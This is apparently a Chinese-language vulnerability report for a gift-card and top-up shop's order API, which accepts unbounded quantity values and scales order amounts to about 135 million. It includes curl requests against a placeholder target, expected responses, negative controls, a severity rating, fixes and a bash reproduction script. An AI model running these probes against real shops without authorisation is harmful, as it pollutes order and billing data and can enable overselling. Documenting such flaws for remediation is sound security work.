# 下单接口 quantity 无上限 → 订单金额线性放大（业务逻辑缺陷）

## 一、前置条件
- 目标为自研卡券/代充商城（本例 nginx 前置，API 前缀 `/api/v1/public/*`）。
- 一个**任意自建** affiliate 账号的 Bearer token（开放注册：`POST /api/v1/affiliate/auth/register` 即可获得，形如 `AF_` + 48 hex）。无需管理员权限、无需余额、无需实名。
- 一个真实在售 `productId`（从 `GET /api/v1/public/catalog` 现取，不要写死）。
- 网络：`curl --noproxy '*'` 直连（或 python `requests` 设 `trust_env=False`）。走代理常见 TLS `unexpected eof` → 全阴性，是该目标第一假阴性来源。

## 二、复现步骤与判据

### 步骤 0：取商品与价格基线
```bash
H=https://<TARGET>; TK='Bearer AF_<48hex>'
curl -sS -k --noproxy '*' "$H/api/v1/public/catalog"
```
期望：`{"products":[{"id":"<PID>","price":135.0,"stock":1,"status":"available","allowBackorder":true,"maxQuantity":null,...}]}`
判据：先记下 `price` 与 `maxQuantity`。`maxQuantity=null` 本身就是「商品层未设单次购买上限」的直接证据。

### 步骤 1：正常数量基线
```bash
curl -sS -k --noproxy '*' -X POST "$H/api/v1/public/orders/wallet-preview" \
  -H 'Content-Type: application/json' -H "Authorization: $TK" \
  --data-binary '{"productId":"<PID>","quantity":1}'
```
期望：200
```json
{"payableAmount":135.0,"availableBalance":0.0,"walletDeduction":0.0,"cashAmount":135.0,"canUseWallet":false,"message":"暂无可用佣金余额","invoiceRequested":false,"invoiceUnitFee":0.0,"invoiceFee":0.0}
```
记下 `payableAmount` 作为单价锚点。

### 步骤 2：主判据——超大 quantity 仍被接受，金额线性放大
```bash
curl -sS -k --noproxy '*' -X POST "$H/api/v1/public/orders/wallet-preview" \
  -H 'Content-Type: application/json' -H "Authorization: $TK" \
  --data-binary '{"productId":"<PID>","quantity":999999}'
```
实测：HTTP 200
```json
{"payableAmount":134999865.0,"availableBalance":0.0,"walletDeduction":0.0,"cashAmount":134999865.0,"canUseWallet":false,...,"invoiceFee":0.0}
```
判据：`payableAmount == price × quantity` 且**无 422/400、无 clamp、无「超过上限」提示** ⇒ 服务端对 quantity 只有下限没有上限。
建议同批再打 2~3 个量级（100 / 10000 / 999999），画一条线性回归确认不是某一个数值的巧合。

### 步骤 3：阴性对照——证明缺失的是「上界」而不是「整体未校验」
```bash
# 期望 422
curl -sS -k --noproxy '*' -X POST "$H/api/v1/public/orders/wallet-preview" \
  -H 'Content-Type: application/json' -H "Authorization: $TK" \
  --data-binary '{"productId":"<PID>","quantity":-1}'
# → 422 {"detail":[{"type":"greater_than_equal","loc":["body","quantity"],"msg":"Input should be greater than or equal to 1","input":-1,"ctx":{"ge":1}}]}

# quantity=0 → 同样 422 greater_than_equal
# quantity=1.5 → 422 int_from_float（类型校验正常）
```
判据：0/-1 被 422 拦、浮点被 422 拦，唯独没有上界 ⇒ 这是「单侧漏校验」，定性与修复建议都应针对上界（`le=<max>`、服务端按商品 `maxQuantity` 强制夹取、并按库存/供货能力二次校验）。

### 步骤 4：确认下单接口同源同契约
`wallet-preview` 与 `POST /api/v1/public/orders` 走同一套计价与服务端校验；真实成单还需过支付网关，因此测试时**只做 preview 与最小金额的建单探测**，不要真的推进支付。

## 三、影响与定级
- 计价链路接受任意正整数 quantity，订单应付金额可线性放大到亿级（实测 134,999,865 元）；`maxQuantity` 为 null 说明商品元数据层也没有兜底。
- 风险面：① 超大额订单造成订单/发票/对账数据污染与报表失真；② 若下游支付网关或风控按 quantity 做批量采购，可能触发超卖、超发、超额结算；③ 若库存/供货校验只在成单时按 SKU 而非按数量判断，可能形成「一单多量」的交付缺口。
- 本次**未真实支付**（`stock=1`、`allowBackorder=true`，成单还需支付网关），无法证明直接资损，故按业务逻辑缺陷报 **medium**，不报 critical。

## 四、失败 / 行为差异的常见原因
1. **走代理**：`curl` 未加 `--noproxy '*'` → TLS unexpected eof / 000，全部假阴性。
2. **Token 失效或权限不足**：`AF_` token 过期、或用游客态调用 → 401/403；先跑一次 `GET /api/v1/public/catalog` 确认通道活着，再用 `wallet-preview` 做会话自证。
3. **productId 不真实**：404 / 422 `product_not_found`。必须从 catalog 现取，别抄历史值。
4. **只打下单接口不打 preview**：`/orders` 可能因库存、支付网关、地址等额外前置条件失败，掩盖 quantity 校验缺失。先用 `wallet-preview` 把「计价层」与「成单层」解耦，再分别记录。
5. **误以为是 integer 溢出**：本缺陷是**缺少上界校验**，不是数值溢出（1e6 量级远未溢出）；修复应按业务上限而非换 64 位类型。
6. **响应被 WAF/网关改写**：若返回 HTML 或统一 200 空壳，先做一条不存在的路径（如 `/api/v1/public/zzz`）对照，确认真实 JSON 后端在应答。

## 五、一键复核脚本（bash）
```bash
#!/usr/bin/env bash
H=${1:?target}; TK=${2:?bearer}; PID=${3:?productId}
P(){ curl -sS -k --noproxy '*' -X POST "$H/api/v1/public/orders/wallet-preview" \
      -H 'Content-Type: application/json' -H "Authorization: $TK" --data-binary "$1" \
      -w '\n[http=%{http_code}]\n'; }
curl -sS -k --noproxy '*' "$H/api/v1/public/catalog" | head -c 800; echo
P "{\"productId\":\"$PID\",\"quantity\":1}"
P "{\"productId\":\"$PID\",\"quantity\":999999}"
P "{\"productId\":\"$PID\",\"quantity\":-1}"
# 期望：1→payableAmount=单价；999999→单价×999999 且 200；-1→422 greater_than_equal
```